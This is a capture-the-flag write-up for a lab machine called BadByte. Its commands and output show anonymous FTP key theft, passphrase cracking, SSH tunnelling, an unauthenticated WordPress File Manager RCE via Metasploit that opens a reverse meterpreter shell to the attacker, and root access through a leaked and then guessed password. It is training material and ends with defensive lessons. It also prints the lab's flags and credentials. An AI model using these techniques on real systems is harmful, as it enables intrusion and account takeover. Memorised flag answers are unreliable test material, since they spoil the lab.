## Description
```Description
Infiltrate BadByte and help us to take over root.
```
## Machine Info
```Info
IP - 10.49.133.72
```

---
## Reconnaissance
- Port Scanning
```bash
PORT      STATE SERVICE REASON         VERSION
22/tcp    open  ssh     syn-ack ttl 62 OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 02:73:0e:bf:50:82:9f:4a:38:c9:51:60:58:96:dc:ea (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQC7DQvbEW1eI1jkj+WsBEweMwZjkLawuMR/XF9TFTZLgu8mEOf82CYKl5GgSPOsOjXW5bSK9MN73krCEHGeqSIBGIeToOAnYkHxei+IpQwctHqx0vYqBxoOeaUr86t9cQKlq2KUuWMVE6IyQohguPbMwpNgRyCASNqrEIOmqEMg+lWn9uDMDBhLA8zr/Qm8ffg8g8C2VpJQXY8sCOzqFp4mzO/b9SpuV5C//YLVap3XcVkUmb+GqlucgfV2YWxSKXynKK/i5mqat+lzBRf0I/FmfUkDJwPHvx9I6XpGUelg7/1hT3GRsRuc6811BPjWtlCEDhPZANlmkT4SLzZXYW2cB8Ik0ygakpi599LoWQkSK6l9Gn9W2kbo2h0C4xbQJf8VgKmzrn0353X7X5Nk2ZtWv08oMl0GZVsBcNKGlC4/32npzOPIefycdTOet5mNpMVEFqVz37bc9MzuD8ltP+HtINI6xPJ07fI/NMOUd4v6KlIn/bCk+zsECyoxgDAhD0E=
|   256 3f:08:2d:2b:69:be:a1:c1:a9:c5:8c:f5:65:80:87:bc (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBAroO3cH5Nexg6K08hZ8VIUc6Gx6+RlXqcEfuiEAX1gc8cZYS671fwmbqitZg4TO+7FXEqPb77dOZ4/FbJ6hB5w=
|   256 2a:9f:2f:97:54:8f:39:ad:84:a3:6e:b3:82:90:a2:89 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIDwCcJiZ9l2iVzY/ZsrVKBcpMqevIOGy7XNuy6l6fenk
30024/tcp open  ftp     syn-ack ttl 62 vsftpd 3.0.5
| ftp-syst:
|   STAT:
| FTP server status:
|      Connected to ::ffff:192.168.160.148
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 3
|      vsFTPd 3.0.5 - secure, fast, stable
|_End of status
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| -rw-r--r--    1 ftp      ftp          1743 Mar 23  2021 id_rsa
|_-rw-r--r--    1 ftp      ftp            78 Mar 23  2021 note.txt
```

- Important Note
    - FTP on Port 30024 `anonymous login allowed`
    - File `id_rsa` SSH-key available

---
## Login FTP
```bash
$ ftp 10.49.133.72 30024
Connected to 10.49.133.72.
220 (vsFTPd 3.0.5)
Name (10.49.133.72:kali): anonymous
331 Please specify the password.
Password:
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> ls
229 Entering Extended Passive Mode (|||62411|)
150 Here comes the directory listing.
-rw-r--r--    1 ftp      ftp          1743 Mar 23  2021 id_rsa
-rw-r--r--    1 ftp      ftp            78 Mar 23  2021 note.txt
226 Directory send OK.
```

- Download Files - `id_rsa`, `note.txt`
- Content - `note.txt`
```bash
$ cat note.txt
I always forget my password. Just let me store an ssh key here.
- errorcauser
```

This discloses a username: **`errorcauser`**.
- `SSH` key login - Password Protected
```bash
$ ssh2john id_rsa > id_rsa.key
$ haiti "$(cat id_rsa.key)"
OpenSSH private key (RSA/DSA + 3DES) [HC: 22911] [JtR: ssh]
$ john id_rsa.key --show
id_rsa:cupcake
```
Passphrase recovered: **`cupcake`**.

---
## SSH Login

```bash
─$ ssh -i id_rsa errorcauser@10.49.133.72
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
Enter passphrase for key 'id_rsa':cupcake
```

- Enumeration
```bash
bash-4.4$ ls
bin  dev  etc  lib  lib64  note.txt
-bash-4.4$ cat note.txt
Hi Error!
I've set up a webserver locally so no one outside could access it.
It is for testing purposes only.  There are still a few things I need to do like setting up a custom theme.
You can check it out, you already know what to do.
-Cth
:)
```

> **Note:** `errorcauser`'s shell is a restricted `bash-4.4` with almost no filesystem visible (`bin dev etc lib lib64`) — the real target is the webserver the note mentions, which is only reachable from inside the box, pushing us toward port forwarding next.

---
## Pivoting

- Check `proxychains` config on the attacker box
```bash
kali@kali:/etc$ egrep '^[^#]' /etc/proxychains.conf
strict_chain
proxy_dns
tcp_read_time_out 15000
tcp_connect_time_out 8000
[ProxyList]
socks5  127.0.0.1 1337
```

- Set up a SOCKS tunnel through the SSH session and scan the target's localhost through it

```bash
kali@kali:/etc$ proxychains nmap -sT 127.0.0.1
ProxyChains-3.1 (http://proxychains.sf.net)
Starting Nmap 7.80 ( https://nmap.org ) at 2021-05-03 14:29 CEST
|S-chain|-<>-127.0.0.1:1337-<><>-127.0.0.1:80-<><>-OK
|S-chain|-<>-127.0.0.1:1337-<><>-127.0.0.1:5900-<--timeout
|S-chain|-<>-127.0.0.1:1337-<><>-127.0.0.1:3389-<--timeout

[REDACTED]

|S-chain|-<>-127.0.0.1:1337-<><>-127.0.0.1:1048-<--timeout
|S-chain|-<>-127.0.0.1:1337-<><>-127.0.0.1:49154-<--timeout
|S-chain|-<>-127.0.0.1:1337-<><>-127.0.0.1:646-<--timeout
Nmap scan report for localhost (127.0.0.1)
Host is up (0.046s latency).
Not shown: 997 closed ports
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
3306/tcp open  mysql
```

Port 80 (the "local-only" webserver from the note) and 3306 (mysql) are only visible through the tunnel — confirming the webserver lives behind loopback on the box.

- Forward the hidden port 80 to our own localhost over the SSH session
```bash
kali@kali:/Downloads$ sudo ssh -i id_rsa -L 80:127.0.0.1:80 errorcauser@10.49.133.72
load pubkey "id_rsa": invalid format
Enter passphrase for key 'id_rsa': cupcake
```

With the `-L 80:127.0.0.1:80` forward active, `http://127.0.0.1` on the attacker box now reaches the webserver that was only locally bound on the target.

---
## Web Exploitation
- Identify the CMS
```bash
kali@kali:/etc$ curl -s http://127.0.0.1 | grep -i wordpress
<meta name="generator" content="WordPress 5.7" />
        </nav></section><section id="recent-comments-2" class="widget widget_recent_comments"><h2 class="widget-title">Recent Comments</h2><nav role="navigation" aria-label="Recent Comments"><ul id="recentcomments"><li class="recentcomments"><span class="comment-author-link"><a href='https://wordpress.org/' rel='external nofollow ugc' class='url'>A WordPress Commenter</a></span> on <a href="http://localhost/?p=1#comment-1">Welcome to Badbyte</a></li></ul></nav></section> </aside><!-- .widget-area -->
                Proudly powered by <a href="https://en-gb.wordpress.org/">WordPress</a>.        </div><!-- .powered-by -->
```
CMS confirmed: **WordPress 5.7**.
- Enumerate installed plugins for known CVEs
```bash
kali@kali:/etc$ nmap -p 80 -vv --script http-wordpress-enum --script-args type="plugins",search-limit=1500 127.0.0.1
Starting Nmap 7.80 ( https://nmap.org ) at 2021-05-03 18:01 CEST
NSE: Loaded 1 scripts for scanning.
NSE: Script Pre-scanning.
NSE: Starting runlevel 1 (of 1) scan.
Initiating NSE at 18:01
Completed NSE at 18:01, 0.00s elapsed
Initiating Ping Scan at 18:01
Scanning 127.0.0.1 [2 ports]
Completed Ping Scan at 18:01, 0.00s elapsed (1 total hosts)
Initiating Connect Scan at 18:01
Scanning localhost (127.0.0.1) [1 port]
Discovered open port 80/tcp on 127.0.0.1
Completed Connect Scan at 18:01, 0.00s elapsed (1 total ports)
NSE: Script scanning 127.0.0.1.
NSE: Starting runlevel 1 (of 1) scan.
Initiating NSE at 18:01
Completed NSE at 18:01, 6.66s elapsed
Nmap scan report for localhost (127.0.0.1)
Host is up, received syn-ack (0.00025s latency).
Scanned at 2021-05-03 18:01:27 CEST for 7s

PORT   STATE SERVICE REASON
80/tcp open  http    syn-ack
| http-wordpress-enum:
| Search limited to top 1500 themes/plugins
|   plugins
|     duplicator 1.3.26
|_    wp-file-manager 6.0

NSE: Script Post-scanning.
NSE: Starting runlevel 1 (of 1) scan.
Initiating NSE at 18:01
Completed NSE at 18:01, 0.00s elapsed
Read data files from: /usr/bin/../share/nmap
Nmap done: 1 IP address (1 host up) scanned in 6.93 seconds
```

Two outdated plugins stand out — `duplicator 1.3.26` and `wp-file-manager 6.0`. Checking CVE databases against these versions:

- **`duplicator 1.3.26`** → **CVE-2020-11738** (directory traversal)
- **`wp-file-manager 6.0`** → **CVE-2020-25213** (unauthenticated remote code execution)
- Exploit `wp-file-manager` RCE with Metasploit
```bash
kali@kali:~$ msfconsole -q
[*] Starting persistent handler(s)...
msf6 > search wp-file-manager

Matching Modules
================

   #  Name                                    Disclosure Date  Rank    Check  Description
   -  ----                                    ---------------  ----    -----  -----------
   0  exploit/multi/http/wp_file_manager_rce  2020-09-09       normal  Yes    WordPress File Manager Unauthenticated Remote Code Execution

Interact with a module by name or index. For example info 0, use 0 or use exploit/multi/http/wp_file_manager_rce
msf6 > use 0
[*] Using configured payload php/meterpreter/reverse_tcp
msf6 exploit(multi/http/wp_file_manager_rce) > set RHOSTS 127.0.0.1
RHOSTS => 127.0.0.1
msf6 exploit(multi/http/wp_file_manager_rce) > set LHOST 10.17.77.120
LHOST => 10.17.77.120
msf6 exploit(multi/http/wp_file_manager_rce) > run

[*] Started reverse TCP handler on 10.17.77.120:4444
[*] Executing automatic check (disable AutoCheck to override)
[+] The target appears to be vulnerable.
[*] 127.0.0.1:80 - Payload is at /wp-content/plugins/wp-file-manager/lib/files/CMRdTO.php
[*] Sending stage (39282 bytes) to 10.49.133.72
[+] Deleted CMRdTO.php
[*] Meterpreter session 1 opened (10.17.77.120:4444 -> 10.49.133.72:58718) at 2021-05-03 19:42:28 +0200

meterpreter > getuid
Server username: cth (1000)
```

Code execution as **`cth`**.
- Drop to a full TTY shell and grab `user.txt`
```bash
meterpreter > shell
Process 1735 created.
Channel 0 created.

python3 -c "import pty;pty.spawn('/bin/bash')"
To run a command as administrator (user "root"), use "sudo <command>".
See "man sudo_root" for details.

<ress/wp-content/plugins/wp-file-manager/lib/files$ cd /home
cth@badbyte:/home$ ls -la
total 16
drwxr-xr-x  4 root root 4096 Mar 23 19:50 .
drwxr-xr-x 24 root root 4096 Mar 22 18:02 ..
drwxr-xr-x  4 cth  cth  4096 Mar 23 21:44 cth
drwxr-xr-x  8 root root 4096 Mar 23 21:30 errorcauser
cth@badbyte:/home$ ls -l cth
total 4
-rw-rw-r-- 1 cth cth 38 Mar 23 21:36 user.txt
cth@badbyte:/home$ cat cth/user.txt
THM{227906201d17d9c45aa93d0122ea1af7}
```

---
## Privilege Escalation

- Hunt for files owned by `cth` across the filesystem
```bash
cth@badbyte:/home$ find / -type f -user cth -exec ls {} + 2>/dev/null
/home/cth/.bash_logout
/home/cth/.bashrc
/home/cth/.cache/motd.legal-displayed
/home/cth/.profile

[REDACTED]

/usr/share/wordpress/wp-snapshots/robots.txt
/usr/share/wordpress/xmlrpc.php
/var/log/bash.log <-------------------------------- interesting!
```

`/var/log/bash.log` is a recorded `script` transcript of `cth`'s own terminal session — it shows his last commands, including one he typed by mistake into the prompt instead of into a password field.
- Read the log
```bash
cth@badbyte:/home$ cat /var/log/bash.log
Script started on 2021-03-23 21:05:06+0000
cth@badbyte:~$ whoami
cth
cth@badbyte:~$ date
Tue 23 Mar 21:05:14 UTC 2021
cth@badbyte:~$ suod su

Command 'suod' not found, did you mean:

  command 'sudo' from deb sudo
  command 'sudo' from deb sudo-ldap

Try: sudo apt install <deb name>

cth@badbyte:~$ G00dP@$sw0rd2020 <----------------------- old password
G00dP@: command not found
cth@badbyte:~$ passwd
Changing password for cth.
(current) UNIX password:
Enter new UNIX password:
Retype new UNIX password:
passwd: password updated successfully
```

`cth` fat-fingered his password at the shell prompt (`G00dP@$sw0rd2020`) before using `passwd` to rotate it — the pattern (`...2020` → next year) is a straightforward guess for the new password.
- Confirm sudo rights with the rotated password and escalate
```bash
cth@badbyte:/home$ sudo -l
[sudo] password for cth: G00dP@$sw0rd2021

Matching Defaults entries for cth on badbyte:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User cth may run the following commands on badbyte:
    (ALL : ALL) ALL
cth@badbyte:/home$ sudo -s
root@badbyte:/home# cd /root
root@badbyte:~# ll
total 24
drwx------  3 root root 4096 Mar 23 21:54 ./
drwxr-xr-x 24 root root 4096 Mar 22 18:02 ../
lrwxrwxrwx  1 root root    9 Mar 23 21:16 .bash_history -> /dev/null
-rw-r--r--  1 root root 3106 Apr  9  2018 .bashrc
-rw-r--r--  1 root root  148 Aug 17  2015 .profile
drwx------  2 root root 4096 Mar 22 18:31 .ssh/
-rw-r--r--  1 root root 1185 Mar 23 21:37 root.txt
root@badbyte:~# cat root.txt
  |      ______    ________   ________              ______        _____________ __________  |
  |     / ____ \  /  ___   \ /   ____ \            / ____ \      /____    ____//   ______/\ |
  |    / /___/_/ /  /__/   //   /   / /\          / /___/_/      \___/   /\___/   /______\/ |
  |   / _____ \ /  ____   //   /   / / /         / _____ \ __   ___ /   / /  /   ____/\     |
  |  / /____/ //  / __/  //   /___/ / /         / /____/ //  | /  //   / /  /   /____\/     |
  | /________//__/ / /__//_________/ /         /________/ |  \/  //___/ /  /   /________    |
  | \________\\__\/  \__\\_________\/          \________\  \    / \___\/  /____________/\   |
  |                                  _________           __/   / /        \____________\/   |
  |                                 /________/\         /_____/ /                           |
  |                                 \________\/         \_____\/                            |

THM{ad485b44f63393b6a9225974909da5fa}

 ________________________
< Made with ❤ by BadByte >
 ------------------------
        \   ^__^
         \  (oo)\_______
            (__)\       )\/\
                ||----w |
                ||     ||
Here we go!!
```

`sudo -l` shows `(ALL : ALL) ALL` — unrestricted sudo — so `sudo -s` drops straight to a root shell.

---
## Flags

|Flag|Value|
|---|---|
|**user.txt**|`THM{227906201d17d9c45aa93d0122ea1af7}`|
|**root.txt**|`THM{ad485b44f63393b6a9225974909da5fa}`|

---
## Attack Chain Summary

```text
nmap (22/ssh, 30024/ftp)
        │
        ▼
Anonymous FTP login -> id_rsa + note.txt ("errorcauser")
        │
        ▼
ssh2john + john vs rockyou.txt -> key passphrase: cupcake
        │
        ▼
SSH as errorcauser (restricted shell) -> note mentions a local-only webserver
        │
        ▼
proxychains nmap 127.0.0.1 (via SSH SOCKS) -> port 80/mysql only visible internally
        │
        ▼
SSH -L 80:127.0.0.1:80 -> forward hidden webserver to attacker box
        │
        ▼
WordPress 5.7 identified -> plugin enum -> duplicator 1.3.26, wp-file-manager 6.0
        │
        ▼
CVE-2020-25213 (wp-file-manager unauth RCE) via Metasploit -> shell as cth
        │
        ▼
user.txt
        │
        ▼
find files owned by cth -> /var/log/bash.log leaks old password typo
        │
        ▼
Password rotation guessed (2020 -> 2021) -> sudo -l -> (ALL:ALL) ALL
        │
        ▼
sudo -s -> root.txt
```

---
## Lessons Learned

- **Anonymous FTP with credential material sitting in it is a direct foothold.** An `id_rsa` and a note admitting "I always forget my password" on an anonymous-write-free FTP share handed over a usable (if passphrase-protected) key with no authentication at all.
- **A weak SSH key passphrase is no better than a weak login password.** `cupcake` fell to `rockyou.txt` in seconds via `ssh2john`/`john`.
- **Binding a service to loopback doesn't make it safe if the box itself is reachable.** The "local-only" WordPress install was still fully exposed to anyone who could SSH in and set up a port forward — true isolation needs a network boundary, not just a bind address.
- **Outdated WordPress plugins are a reliable RCE source.** `wp-file-manager` 6.0 had a known unauthenticated RCE (CVE-2020-25213) that Metasploit weaponizes out of the box — plugin version hygiene matters as much as core WordPress updates.
- **Terminal session logging can leak secrets typed by mistake.** `cth`'s password, mistyped at a bare prompt instead of into `passwd`'s prompt, was preserved in `/var/log/bash.log` — and a predictable year-based rotation scheme (`...2020` → `...2021`) made the _current_ password guessable from the _old_ one.

---

## Appendix A — Credentials and Hashes

|Account|Secret|Notes|
|---|---|---|
|id_rsa (key passphrase)|`cupcake`|Cracked via `ssh2john` + `john` vs rockyou.txt|
|errorcauser|SSH key auth (`id_rsa` / `cupcake`)|Restricted `bash-4.4` shell|
|cth|`G00dP@$sw0rd2020` (old) → `G00dP@$sw0rd2021` (current, guessed)|Old password leaked via `/var/log/bash.log`; new password guessed from the year-increment pattern|
|user.txt|`THM{227906201d17d9c45aa93d0122ea1af7}`||
|root.txt|`THM{ad485b44f63393b6a9225974909da5fa}`||

---
## Appendix C — References

- Metasploit module: `exploit/multi/http/wp_file_manager_rce`
- CVE-2020-11738 — Duplicator plugin directory traversal
- CVE-2020-25213 — WP File Manager unauthenticated RCE

---

_Writeup by **Gh0ulH4x** — BadByte (TryHackMe)._